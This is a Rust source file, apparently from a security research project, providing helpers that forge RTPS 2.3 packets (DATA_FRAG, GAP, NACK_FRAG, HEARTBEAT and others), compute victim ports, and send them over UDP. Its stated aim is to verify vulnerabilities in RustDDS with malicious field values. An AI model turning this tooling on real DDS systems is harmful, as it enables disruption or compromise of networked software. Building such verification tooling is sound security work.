//! RTPS packet forging library for RustDDS vulnerability verification.
//!
//! All packets are PROTOCOL-VALID RTPS 2.3 — only field VALUES are malicious.
//! Wire layouts mirror rustdds's parsers (messages/header.rs,
//! messages/submessages/*.rs, structure/sequence_number.rs).

use std::io;
use std::net::{SocketAddr, UdpSocket};

/// EntityId wire order: [key[3], kind] (4 bytes, raw).
/// SEDP_BUILTIN_PUBLICATIONS_{WRITER,READER}: key [0,0,3], kinds 0xC2/0xC7.
pub const SEDP_PUBS_WRITER: [u8; 4] = [0x00, 0x00, 0x03, 0xc2]; // 000003.c2
pub const SEDP_PUBS_READER: [u8; 4] = [0x00, 0x00, 0x03, 0xc7]; // 000003.c7
pub const SPDP_PART_WRITER: [u8; 4] = [0x00, 0x01, 0x00, 0xc2]; // 000100.c2
pub const SPDP_PART_READER: [u8; 4] = [0x00, 0x01, 0x00, 0xc7]; // 000100.c7

pub const KIND_ACKNACK: u8 = 0x06;
pub const KIND_DATA_FRAG: u8 = 0x16;
pub const KIND_HEARTBEAT: u8 = 0x07;
pub const KIND_GAP: u8 = 0x08;
pub const KIND_NACK_FRAG: u8 = 0x12;

/// RTPS 2.3 message header: "RTPS" + ver(2,5) + vendor + guid_prefix.
pub fn rtps_header(guid_prefix: [u8; 12]) -> Vec<u8> {
    let mut v = Vec::with_capacity(20);
    v.extend_from_slice(b"RTPS");
    v.extend_from_slice(&[2, 5]); // protocol version 2.5
    v.extend_from_slice(&[1, 0x13]); // vendor id (arbitrary, not checked)
    v.extend_from_slice(&guid_prefix);
    v
}

/// SequenceNumber wire: high i32 word first, then low u32 word,
/// each encoded in message endianness (RTPS spec 9.4.2.5).
pub fn sn_bytes(v: i64) -> [u8; 8] {
    let high = (v >> 32) as i32;
    let low = (v & 0xFFFF_FFFF) as u32;
    let mut b = [0u8; 8];
    b[0..4].copy_from_slice(&high.to_le_bytes());
    b[4..8].copy_from_slice(&low.to_le_bytes());
    b
}

/// Submessage header: kind + flags(bit0=1 -> LittleEndian) + content_length u16 LE.
/// content_length = exact body length (non-zero -> fixed length semantics).
fn submessage(kind: u8, content: &[u8]) -> Vec<u8> {
    let mut v = Vec::with_capacity(4 + content.len());
    v.push(kind);
    v.push(0x01); // little-endian flag
    let len = content.len() as u16;
    v.extend_from_slice(&len.to_le_bytes());
    v.extend_from_slice(content);
    v
}

/// DATA_FRAG. No inline QoS (octets_to_inline_qos = 28, the minimum).
pub fn datafrag(
    reader_id: [u8; 4],
    writer_id: [u8; 4],
    writer_sn: i64,
    fragment_starting_num: u32,
    fragments_in_submessage: u16,
    fragment_size: u16,
    data_size: u32,
    payload: &[u8],
) -> Vec<u8> {
    let mut c = Vec::with_capacity(32 + payload.len());
    c.extend_from_slice(&0u16.to_le_bytes()); // extraFlags
    c.extend_from_slice(&28u16.to_le_bytes()); // octetsToInlineQos
    c.extend_from_slice(&reader_id);
    c.extend_from_slice(&writer_id);
    c.extend_from_slice(&sn_bytes(writer_sn));
    c.extend_from_slice(&fragment_starting_num.to_le_bytes());
    c.extend_from_slice(&fragments_in_submessage.to_le_bytes());
    c.extend_from_slice(&fragment_size.to_le_bytes());
    c.extend_from_slice(&data_size.to_le_bytes());
    c.extend_from_slice(payload);
    submessage(KIND_DATA_FRAG, &c)
}

/// HEARTBEAT (Final flag unset so reader must ACKNACK; not required for trigger).
pub fn heartbeat(reader_id: [u8; 4], writer_id: [u8; 4], first_sn: i64, last_sn: i64, count: i32) -> Vec<u8> {
    let mut c = Vec::with_capacity(28);
    c.extend_from_slice(&reader_id);
    c.extend_from_slice(&writer_id);
    c.extend_from_slice(&sn_bytes(first_sn));
    c.extend_from_slice(&sn_bytes(last_sn));
    c.extend_from_slice(&count.to_le_bytes());
    submessage(KIND_HEARTBEAT, &c)
}

/// GAP. gap_list = SequenceNumberSet{base, numBits, words}.
pub fn gap(reader_id: [u8; 4], writer_id: [u8; 4], gap_start: i64, base: i64, num_bits: u32, words: &[u32]) -> Vec<u8> {
    let mut c = Vec::with_capacity(28 + 4 * words.len());
    c.extend_from_slice(&reader_id);
    c.extend_from_slice(&writer_id);
    c.extend_from_slice(&sn_bytes(gap_start));
    c.extend_from_slice(&sn_bytes(base));
    c.extend_from_slice(&num_bits.to_le_bytes());
    for w in words {
        c.extend_from_slice(&w.to_le_bytes());
    }
    submessage(KIND_GAP, &c)
}

/// NACK_FRAG. fragment_number_state = FragmentNumberSet{base: u32, numBits, words},
/// plus a trailing `count: i32` (rustdds NackFrag has 5 fields).
pub fn nackfrag(reader_id: [u8; 4], writer_id: [u8; 4], writer_sn: i64, frag_base: u32, num_bits: u32, words: &[u32]) -> Vec<u8> {
    let mut c = Vec::with_capacity(32 + 4 * words.len());
    c.extend_from_slice(&reader_id);
    c.extend_from_slice(&writer_id);
    c.extend_from_slice(&sn_bytes(writer_sn));
    c.extend_from_slice(&frag_base.to_le_bytes());
    c.extend_from_slice(&num_bits.to_le_bytes());
    for w in words {
        c.extend_from_slice(&w.to_le_bytes());
    }
    c.extend_from_slice(&1i32.to_le_bytes()); // count (unchecked by receiver)
    submessage(KIND_NACK_FRAG, &c)
}

/// ACKNACK (diagnostic): reader_sn_state with given base/bits; count fixed.
pub fn acknack(reader_id: [u8; 4], writer_id: [u8; 4], base: i64, num_bits: u32, words: &[u32]) -> Vec<u8> {
    let mut c = Vec::with_capacity(24 + 4 * words.len());
    c.extend_from_slice(&reader_id);
    c.extend_from_slice(&writer_id);
    c.extend_from_slice(&sn_bytes(base));
    c.extend_from_slice(&num_bits.to_le_bytes());
    for w in words {
        c.extend_from_slice(&w.to_le_bytes());
    }
    c.extend_from_slice(&1i32.to_le_bytes()); // count
    submessage(KIND_ACKNACK, &c)
}

/// Assemble header + submessages into one UDP datagram.
pub fn assemble(guid_prefix: [u8; 12], submessages: &[Vec<u8>]) -> Vec<u8> {
    let mut v = rtps_header(guid_prefix);
    for s in submessages {
        v.extend_from_slice(s);
    }
    v
}

/// One-shot UDP send from an ephemeral local port.
pub fn send_packet(packet: &[u8], dst: SocketAddr) -> io::Result<usize> {
    let sock = UdpSocket::bind(if dst.is_ipv4() { "127.0.0.1:0" } else { "[::1]:0" })?;
    sock.send_to(packet, dst)
}

/// Victim ports for domain 87, participant_id 0 (RTPS formula PB+DG*d+dX).
pub const DOMAIN: u16 = 87;
pub fn user_unicast_port(participant_id: u32) -> u16 {
    (7400 + 250 * 87 + 11 + 250 * participant_id) as u16
} // = 29161 + 250*pid
pub fn meta_unicast_port(participant_id: u32) -> u16 {
    (7400 + 250 * 87 + 1 + 250 * participant_id) as u16
} // = 29151 + 250*pid

/// Random-ish deterministic prefix for a test (avoid zero: rustdds may treat
/// zero prefix specially).
pub fn make_prefix(seed: u64) -> [u8; 12] {
    let mut p = [0u8; 12];
    p[0] = 0xAA;
    p[1] = 0xBB;
    p[2..10].copy_from_slice(&seed.to_be_bytes());
    p
}

/// Extract wire bytes of a GUID prefix via speedy Writable (public impl).
pub fn guid_prefix_bytes(g: &rustdds::GUID) -> [u8; 12] {
    use speedy::Writable;
    let v = g.prefix.write_to_vec().expect("prefix write");
    let mut a = [0u8; 12];
    a.copy_from_slice(&v);
    a
}

/// Extract wire bytes of an EntityId via speedy Writable (public impl).
pub fn entity_wire_bytes(e: &rustdds::GUID) -> [u8; 4] {
    use speedy::Writable;
    let v = e.entity_id.write_to_vec().expect("entity write");
    let mut a = [0u8; 4];
    a.copy_from_slice(&v);
    a
}

/// CDR-LE encoding of victim's `Msg { id: u32, text: String }` (with_key).
pub fn cdr_msg(id: u32, text: &str) -> Vec<u8> {
    // id:u32 (offset 0), string length field is 4-aligned already -> NO padding
    let mut v = Vec::new();
    v.extend_from_slice(&id.to_le_bytes());
    let len = text.len() as u32 + 1; // includes NUL
    v.extend_from_slice(&len.to_le_bytes());
    v.extend_from_slice(text.as_bytes());
    v.push(0); // NUL
    while v.len() % 4 != 0 { v.push(0); } // pad to 4
    v
}

/// SerializedPayload = encapsulation header (CDR-LE = 0x0001, options 0x0000) + body.
pub fn cdr_payload(body: &[u8]) -> Vec<u8> {
    let mut v = vec![0x00, 0x01, 0x00, 0x00];
    v.extend_from_slice(body);
    v
}

pub const KIND_DATA: u8 = 0x15;

/// DATA submessage. kind_flag: "data" => Data flag (0x04), "key" => Key flag
/// (0x08, dispose/unregister semantics). No inline QoS (octetsToInlineQos=16).
pub fn data_sub(
    reader_id: [u8; 4],
    writer_id: [u8; 4],
    writer_sn: i64,
    key_only: bool,
    payload: &[u8],
) -> Vec<u8> {
    let mut c = Vec::with_capacity(20 + payload.len());
    c.extend_from_slice(&0u16.to_le_bytes()); // extraFlags
    c.extend_from_slice(&16u16.to_le_bytes()); // octetsToInlineQos
    c.extend_from_slice(&reader_id);
    c.extend_from_slice(&writer_id);
    c.extend_from_slice(&sn_bytes(writer_sn));
    c.extend_from_slice(payload);
    let flags: u8 = 0x01 | if key_only { 0x08 } else { 0x04 };
    submessage_flags(KIND_DATA, flags, &c)
}

fn submessage_flags(kind: u8, flags: u8, content: &[u8]) -> Vec<u8> {
    let mut v = Vec::with_capacity(4 + content.len());
    v.push(kind);
    v.push(flags);
    v.extend_from_slice(&(content.len() as u16).to_le_bytes());
    v.extend_from_slice(content);
    v
}

/// PL_CDR-LE payload: encaps [0x00,0x03,0x00,0x00] + parameters + SENTINEL.
/// Each param: pid u16 LE, len u16 LE, data padded to 4.
pub fn pl_cdr_params(params: &[(u16, Vec<u8>)]) -> Vec<u8> {
    let mut v = vec![0x00, 0x03, 0x00, 0x00];
    for (pid, data) in params {
        let mut padded = data.clone();
        while padded.len() % 4 != 0 { padded.push(0); }
        v.extend_from_slice(&pid.to_le_bytes());
        v.extend_from_slice(&(padded.len() as u16).to_le_bytes());
        v.extend_from_slice(&padded);
    }
    v.extend_from_slice(&0x0001u16.to_le_bytes()); // PID_SENTINEL
    v.extend_from_slice(&0u16.to_le_bytes());
    v
}
